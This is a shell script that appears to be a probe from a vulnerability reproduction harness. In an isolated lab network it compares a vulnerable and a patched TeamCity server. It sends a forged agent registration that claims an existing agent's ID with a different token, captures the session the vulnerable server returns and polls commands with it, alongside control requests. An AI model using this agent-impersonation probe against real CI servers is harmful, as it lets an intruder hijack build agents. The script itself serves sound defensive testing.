#!/bin/sh
# HTTP probe executed *inside* the isolated `attacker` container on the
# internal-only tc-net.  Emits one KEY=VALUE observation per line; test.sh
# parses it on the host and turns it into result.json.
#
# Everything here is deterministic: one forged registration, one positive
# control with the real token, one selective-patch control with a nonexistent
# agent ID, one attacker session poll and one bogus-session negative control.
set -u

ADMIN="${ADMIN:-admin:AdminPass123!}"
VULN_URL="${VULN_URL:-http://tc-vuln:8111}"
FIXED_URL="${FIXED_URL:-http://tc-fixed:8111}"
H="${H:-/tmp/h}"
TMP=$(mktemp -d)
trap 'rm -rf "$TMP"' EXIT

emit() { printf '%s=%s\n' "$1" "$2"; }

attr() { printf '%s' "$1" | sed -n "s/.* $2=\"\([^\"]*\)\".*/\1/p"; }

agent_xml() {
  curl -sS --max-time 15 -u "$ADMIN" \
    "$1/app/rest/agents/id:$2?fields=id,name,connected,authorized" 2>/dev/null || true
}

agent_count() {
  # authorized:any counts every registered agent, including unauthorized ones
  # left behind by a previous run; the clean seed must report exactly 1.
  n=$(curl -sS --max-time 15 -u "$ADMIN" \
    "$1/app/rest/agents?locator=authorized:any&fields=count" 2>/dev/null \
    | sed -n 's/.*count="\([0-9]*\)".*/\1/p')
  printf '%s' "${n:-}"
}

wait_up() {
  i=0
  while [ "$i" -lt 180 ]; do
    code=$(curl -sS -o /dev/null -w '%{http_code}' --max-time 5 "$1/login.html" 2>/dev/null || true)
    case "$code" in
      200|401) return 0 ;;
    esac
    i=$((i + 1))
    sleep 2
  done
  return 1
}

wait_agent_count() { # $1=base url -> count once the REST API is ready
  i=0
  while [ "$i" -lt 120 ]; do
    n=$(agent_count "$1")
    if [ -n "$n" ]; then
      printf '%s' "$n"
      return 0
    fi
    i=$((i + 1))
    sleep 2
  done
  printf '%s' ""
  return 1
}

wait_victim_connected() {
  i=0
  while [ "$i" -lt 150 ]; do
    xml=$(agent_xml "$VULN_URL" 1)
    if [ "$(attr "$xml" authorized)" = "true" ] && [ "$(attr "$xml" connected)" = "true" ]; then
      return 0
    fi
    i=$((i + 1))
    sleep 2
  done
  return 1
}

register() { # $1=base url $2=body file $3=tag -> status code
  code=$(curl -sS --max-time 60 -D "$TMP/$3.hdr" -o "$TMP/$3.body" -w '%{http_code}' \
    -H 'Content-Type: application/xml; charset=UTF-8' \
    -H 'User-Agent: TeamCity Agent 2026.2.2' \
    --data-binary "@$2" "$1/app/agents/v1/register" 2>/dev/null) || code=000
  printf '%s' "$code"
}

body_agent() { sed -n 's:.*<agentId>\([0-9]*\)</agentId>.*:\1:p' "$1" 2>/dev/null | head -1; }
body_token() { sed -n 's:.*<token>\([^<]*\)</token>.*:\1:p' "$1" 2>/dev/null | head -1; }
header_session() {
  grep -i '^TeamCity-AgentSessionId:' "$1" 2>/dev/null | head -1 \
    | sed 's/^[^:]*: *//' | tr -d '\r'
}

emit VULN_UP "$(wait_up "$VULN_URL" && echo 1 || echo 0)"
emit FIXED_UP "$(wait_up "$FIXED_URL" && echo 1 || echo 0)"
emit VULN_SEED_AGENT_COUNT "$(wait_agent_count "$VULN_URL")"
emit FIXED_SEED_AGENT_COUNT "$(wait_agent_count "$FIXED_URL")"
emit VULN_VICTIM_CONNECTED "$(wait_victim_connected && echo 1 || echo 0)"

# 1. The forged registration: claim agent 1, present a different token.
vst=$(register "$VULN_URL" "$H/forged-register.xml" vuln-forged)
fst=$(register "$FIXED_URL" "$H/forged-register.xml" fixed-forged)
emit VULN_FORGED_STATUS "$vst"
emit FIXED_FORGED_STATUS "$fst"

vid=$(body_agent "$TMP/vuln-forged.body")
vtok=$(body_token "$TMP/vuln-forged.body")
vsid=$(header_session "$TMP/vuln-forged.hdr")
emit VULN_FORGED_AGENT "$vid"
emit VULN_FORGED_TOKEN "$vtok"
emit VULN_FORGED_SESSION "$vsid"

if [ -n "$vid" ]; then
  nx=$(agent_xml "$VULN_URL" "$vid")
  emit VULN_NEW_NAME "$(attr "$nx" name)"
  emit VULN_NEW_AUTHORIZED "$(attr "$nx" authorized)"
  emit VULN_NEW_CONNECTED "$(attr "$nx" connected)"
fi

vx=$(agent_xml "$VULN_URL" 1)
emit VULN_VICTIM_AUTHORIZED "$(attr "$vx" authorized)"
emit VULN_VICTIM_STATE_CONNECTED "$(attr "$vx" connected)"

fx=$(agent_xml "$FIXED_URL" 1)
emit FIXED_VICTIM_AUTHORIZED "$(attr "$fx" authorized)"

# 2. The session returned by the vulnerable server: a real session long-polls,
#    a bogus session is rejected with 401.
poll_rc=0
poll_status=$(curl -sS --max-time 4 -o /dev/null -w '%{http_code}' \
  -H "TeamCity-AgentSessionId: $vsid" \
  -H 'User-Agent: TeamCity Agent 2026.2.2' \
  "$VULN_URL/app/agents/v1/commands/next" 2>/dev/null) || poll_rc=$?
emit VULN_SESSION_POLL_STATUS "$poll_status"
emit VULN_SESSION_POLL_RC "$poll_rc"

bogus=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' \
  -H 'TeamCity-AgentSessionId: 1:00000000000000000000000000000000' \
  -H 'User-Agent: TeamCity Agent 2026.2.2' \
  "$VULN_URL/app/agents/v1/commands/next" 2>/dev/null || true)
emit VULN_BOGUS_SESSION_STATUS "$bogus"

# 3. Controls: the patch is selective, and the vulnerable server still accepts
#    legitimate registrations.
vcs=$(register "$VULN_URL" "$H/controls/register-correct-token.xml" vuln-correct)
vgs=$(register "$VULN_URL" "$H/controls/register-nonexistent-agent.xml" vuln-ghost)
fcs=$(register "$FIXED_URL" "$H/controls/register-correct-token.xml" fixed-correct)
fgs=$(register "$FIXED_URL" "$H/controls/register-nonexistent-agent.xml" fixed-ghost)
emit VULN_CORRECT_STATUS "$vcs"
emit VULN_CORRECT_AGENT "$(body_agent "$TMP/vuln-correct.body")"
emit VULN_GHOST_STATUS "$vgs"
emit VULN_GHOST_AGENT "$(body_agent "$TMP/vuln-ghost.body")"
emit FIXED_CORRECT_STATUS "$fcs"
emit FIXED_CORRECT_AGENT "$(body_agent "$TMP/fixed-correct.body")"
emit FIXED_GHOST_STATUS "$fgs"
emit FIXED_GHOST_AGENT "$(body_agent "$TMP/fixed-ghost.body")"
